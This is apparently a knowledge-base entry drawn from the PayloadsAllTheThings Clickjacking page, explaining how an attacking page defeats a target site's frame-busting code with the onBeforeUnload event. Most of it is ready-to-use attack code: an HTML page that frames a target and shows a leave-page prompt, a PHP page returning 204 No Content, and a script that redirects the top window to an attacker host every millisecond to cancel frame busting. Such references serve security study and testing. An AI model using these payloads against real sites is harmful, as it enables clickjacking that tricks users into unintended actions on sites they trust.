---
id: patt-clickjacking-onbeforeunload-event
name: Clickjacking — OnBeforeUnload Event
description: * The `onBeforeUnload` event could be used to evade frame busting code. This event is called when the frame busting code wants to destroy the iframe by loading 
tags: [web, payloadsallthethings, clickjacking, ui-redress]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Clickjacking/README.md
---

## OnBeforeUnload Event

* The `onBeforeUnload` event could be used to evade frame busting code. This event is called when the frame busting code wants to destroy the iframe by loading the URL in the whole web page and not only in the iframe. The handler function returns a string that is prompted to the user asking confirm if he wants to leave the page. When this string is displayed to the user is likely to cancel the navigation, defeating target's frame busting attempt.

* The attacker can use this attack by registering an unload event on the top page using the following example code:

```html
<h1>www.fictitious.site</h1>
<script>
    window.onbeforeunload = function()
    {
        return " Do you want to leave fictitious.site?";
    }
</script>
<iframe src="http://target site">
```

* The previous technique requires the user interaction but, the same result, can be achieved without prompting the user. To do this the attacker have to automatically cancel the incoming navigation request in an onBeforeUnload event handler by repeatedly submitting (for example every millisecond) a navigation request to a web page that responds with a _"HTTP/1.1 204 No Content"_ header.

204 page:

```php
<?php
    header("HTTP/1.1 204 No Content");
?>
```

Attacker's Page:

```js
<script>
    var prevent_bust = 0;
    window.onbeforeunload = function() {
        prevent_bust++;
    };
    setInterval(
        function() {
            if (prevent_bust > 0) {
                prevent_bust -= 2;
                window.top.location = "http://attacker.site/204.php";
            }
        }, 1);
</script>
<iframe src="http://target site">
```
